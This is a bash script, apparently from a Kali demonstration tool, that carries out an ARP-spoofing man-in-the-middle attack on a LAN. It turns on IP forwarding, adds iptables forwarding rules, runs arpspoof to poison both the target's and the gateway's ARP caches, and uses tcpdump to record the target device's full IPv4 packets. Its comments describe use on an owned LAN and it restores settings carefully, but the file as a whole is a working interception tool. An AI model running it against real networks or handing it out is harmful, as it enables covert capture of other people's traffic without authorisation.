#!/usr/bin/env bash
# Capture a single device's gateway-bound IPv4 traffic on an owned LAN.
# Run in the foreground so Ctrl+C always triggers cleanup.
set -Eeuo pipefail

usage() {
  cat <<'EOF'
Usage: sudo bash kali-mitm-demo.sh INTERFACE TARGET_IP GATEWAY_IP OUTPUT.pcap [SECONDS] [MAX_MIB]

Example:
  sudo bash kali-mitm-demo.sh eth0 192.168.1.50 192.168.1.1 ./demo.pcap 120 256

The target, gateway, and Kali interface must be on the same IPv4 LAN.
The run is quiet while active. It ends after SECONDS (default: 120),
around MAX_MIB of capture data (default: 256), or on Ctrl+C.
It records full IPv4 packets sent through the gateway. IPv6 and direct
local-peer traffic are outside this capture. TLS and VPN payloads stay encrypted.
Use a dedicated Kali demo machine because changing IPv4 forwarding can reset
other IPv4 network settings. Check target connectivity after the run.
EOF
}

fail() {
  printf 'Error: %s\n' "$*" >&2
  exit 1
}

if [[ ${1:-} == --help || ${1:-} == -h ]]; then
  usage
  exit 0
fi

(( $# >= 4 && $# <= 6 )) || { usage >&2; exit 2; }
(( EUID == 0 )) || fail 'Run this script with sudo.'

interface=$1
target=$2
gateway=$3
output=$4
duration=${5:-120}
max_mib=${6:-256}
parent_pid=${KALI_MITM_PARENT_PID:-}

[[ $interface =~ ^[a-zA-Z0-9_.-]+$ ]] || fail 'Invalid interface name.'
[[ $duration =~ ^[1-9][0-9]*$ ]] || fail 'SECONDS must be a positive integer.'
[[ $max_mib =~ ^[1-9][0-9]*$ ]] || fail 'MAX_MIB must be a positive integer.'
(( duration <= 86400 && max_mib <= 10240 )) || fail 'SECONDS must be at most 86400 and MAX_MIB at most 10240.'
[[ -z $parent_pid || $parent_pid =~ ^[1-9][0-9]*$ ]] || fail 'KALI_MITM_PARENT_PID must be a process ID.'
max_bytes=$((max_mib * 1024 * 1024))

valid_ipv4() {
  local address=$1 octet
  local -a octets
  [[ $address =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}$ ]] || return 1
  IFS=. read -r -a octets <<< "$address"
  for octet in "${octets[@]}"; do
    [[ $octet == 0 || $octet != 0* ]] || return 1
    (( 10#$octet <= 255 )) || return 1
  done
}

valid_ipv4 "$target" || fail 'TARGET_IP must be a valid IPv4 address.'
valid_ipv4 "$gateway" || fail 'GATEWAY_IP must be a valid IPv4 address.'
[[ $target != "$gateway" ]] || fail 'Target and gateway must differ.'

for tool in ip iptables tcpdump arpspoof flock ps stat; do
  command -v "$tool" >/dev/null 2>&1 || fail "Missing $tool. Install the Kali dsniff, tcpdump, and iptables packages."
done

ip link show dev "$interface" >/dev/null 2>&1 || fail 'Interface does not exist.'
ip -o -4 addr show dev "$interface" | grep -q ' inet ' || fail 'Interface has no IPv4 address.'
ip -o link show dev "$interface" | grep -q 'link/ether' || fail 'Interface does not support Ethernet ARP.'

check_on_link() {
  local address=$1 route
  route=$(ip -4 route get "$address" 2>/dev/null) || fail "No route to $address."
  [[ $route != local\ * ]] || fail "$address is an address on this Kali machine."
  [[ " $route " == *" dev $interface "* && " $route " != *" via "* ]] || \
    fail "$address is not directly reachable through $interface."
}

check_on_link "$target"
check_on_link "$gateway"

lock_dir=/run/lock/snifferoo
[[ -d /run/lock ]] || fail '/run/lock is unavailable.'
if [[ -e $lock_dir || -L $lock_dir ]]; then
  [[ -d $lock_dir && ! -L $lock_dir ]] || fail "$lock_dir is not a directory."
else
  mkdir -m 700 -- "$lock_dir" || fail "Could not create $lock_dir."
fi
[[ $(stat -c %u -- "$lock_dir") == 0 && $(stat -c %a -- "$lock_dir") == 700 ]] ||
  fail "$lock_dir must be private and owned by root."
exec 9>>"$lock_dir/capture.lock"
flock -n 9 || fail 'Another capture or installation is already running.'

case $output in
  /*) ;;
  *) output="$(pwd -P)/$output" ;;
esac
[[ -d $(dirname -- "$output") ]] || fail 'The output directory does not exist.'
[[ -w $(dirname -- "$output") ]] || fail 'The output directory is not writable.'
[[ ! -e $output && ! -L $output ]] || fail 'The output file already exists.'
umask 077

state_dir=$(mktemp -d)
arp_pid=
capture_pid=
out_rule_added=0
in_rule_added=0
forward_saved=$(< /proc/sys/net/ipv4/ip_forward)
redirect_all_saved=$(< /proc/sys/net/ipv4/conf/all/send_redirects)
redirect_iface_saved=$(< "/proc/sys/net/ipv4/conf/$interface/send_redirects")
rule_tag="kali-mitm-demo-$$"
out_rule=(-i "$interface" -o "$interface" -s "$target/32" -m comment --comment "$rule_tag-out" -j ACCEPT)
in_rule=(-i "$interface" -o "$interface" -d "$target/32" -m comment --comment "$rule_tag-in" -j ACCEPT)

cleanup() {
  local status=$? cleanup_failed=0
  trap - EXIT
  trap '' INT TERM HUP
  set +e

  # Both programs handle SIGTERM. arpspoof sends corrective ARP replies.
  if [[ -n $arp_pid ]]; then
    stop_child "$arp_pid" 25 "$state_dir/arp.forced"
  fi
  if [[ -n $capture_pid ]]; then
    stop_child "$capture_pid" 5 "$state_dir/capture.forced"
  fi

  if [[ -e $state_dir/arp.forced || -e $state_dir/capture.forced ]]; then
    printf 'Warning: A capture process required a forced stop. Verify the target and gateway ARP entries.\n' >&2
    cleanup_failed=1
  fi

  if (( in_rule_added )); then
    iptables -w 5 -D FORWARD "${in_rule[@]}" || cleanup_failed=1
  fi
  if (( out_rule_added )); then
    iptables -w 5 -D FORWARD "${out_rule[@]}" || cleanup_failed=1
  fi

  if [[ $(< /proc/sys/net/ipv4/ip_forward) != "$forward_saved" ]]; then
    printf '%s\n' "$forward_saved" > /proc/sys/net/ipv4/ip_forward || cleanup_failed=1
  fi
  printf '%s\n' "$redirect_all_saved" > /proc/sys/net/ipv4/conf/all/send_redirects || cleanup_failed=1
  printf '%s\n' "$redirect_iface_saved" > "/proc/sys/net/ipv4/conf/$interface/send_redirects" || cleanup_failed=1

  if (( status != 0 && status != 130 && status != 143 && status != 129 )); then
    [[ ! -s $state_dir/arp.log ]] || { printf 'arpspoof output:\n' >&2; tail -n 10 "$state_dir/arp.log" >&2; }
    [[ ! -s $state_dir/capture.log ]] || { printf 'tcpdump output:\n' >&2; tail -n 10 "$state_dir/capture.log" >&2; }
  fi
  if (( status == 0 )) && [[ -f $output ]]; then
    capture_bytes=$(stat -c %s -- "$output")
    if (( capture_bytes <= 24 )); then
      printf 'Warning: No target IPv4 packets were captured. Check target activity and LAN isolation.\n' >&2
      status=1
    fi
  fi
  rm -f -- "$state_dir/arp.log" "$state_dir/capture.log" "$state_dir/arp.forced" "$state_dir/capture.forced"
  rmdir -- "$state_dir"

  if (( cleanup_failed )); then
    printf 'Warning: A network setting or firewall rule could not be restored. Inspect this Kali machine.\n' >&2
    (( status == 0 )) && status=1
  fi
  exit "$status"
}

stop_child() {
  local pid=$1 limit=$2 marker=$3 attempt
  kill -TERM "$pid" 2>/dev/null
  for ((attempt = 0; attempt < limit; attempt++)); do
    child_running "$pid" || break
    sleep 1
  done
  if child_running "$pid"; then
    : > "$marker"
    kill -KILL "$pid" 2>/dev/null
    sleep 1
  fi
  if ! child_running "$pid"; then
    wait "$pid" 2>/dev/null
  fi
}

child_running() {
  local state
  state=$(ps -o stat= -p "$1" 2>/dev/null) || return 1
  state=${state//[[:space:]]/}
  [[ -n $state && $state != Z* ]]
}

if [[ -n $parent_pid ]]; then
  child_running "$parent_pid" || fail 'The GUI process is no longer running.'
fi

trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM
trap 'exit 129' HUP

# Enabling ip_forward can reset other IPv4 sysctls to router defaults. Use a
# dedicated Kali demo machine if it has custom network settings.
if [[ $(< /proc/sys/net/ipv4/ip_forward) != 1 ]]; then
  printf '1\n' > /proc/sys/net/ipv4/ip_forward
fi
printf '0\n' > /proc/sys/net/ipv4/conf/all/send_redirects
printf '0\n' > "/proc/sys/net/ipv4/conf/$interface/send_redirects"

# These two narrow rules allow only the selected device to be forwarded.
iptables -w 5 -I FORWARD 1 "${out_rule[@]}"
out_rule_added=1
iptables -w 5 -I FORWARD 1 "${in_rule[@]}"
in_rule_added=1

# The shell creates the file with noclobber and keeps its descriptor open for
# tcpdump, so a different user cannot replace a precreated capture file.
( set -C; exec tcpdump -i "$interface" -Q in -s 0 -U -nn -Z root -w - \
  "ip and host $target" > "$output" 2> "$state_dir/capture.log" ) &
capture_pid=$!
sleep 1
child_running "$capture_pid" || fail 'tcpdump stopped during startup.'

# -r poisons the target and gateway together. -c own requests corrective ARP
# replies on normal exit without forging the real host's Ethernet source.
arpspoof -i "$interface" -c own -t "$target" -r "$gateway" \
  > "$state_dir/arp.log" 2>&1 &
arp_pid=$!
sleep 2
child_running "$arp_pid" || fail 'arpspoof stopped during startup.'

elapsed=0
while (( elapsed < duration )); do
  if [[ -n $parent_pid ]] && ! child_running "$parent_pid"; then
    break
  fi
  child_running "$capture_pid" || fail 'tcpdump stopped before the capture ended.'
  child_running "$arp_pid" || fail 'arpspoof stopped before the capture ended.'
  if [[ -f $output ]] && (( $(stat -c %s -- "$output") >= max_bytes )); then
    break
  fi
  sleep 1
  elapsed=$((elapsed + 1))
done
child_running "$capture_pid" || fail 'tcpdump stopped before the capture ended.'
child_running "$arp_pid" || fail 'arpspoof stopped before the capture ended.'
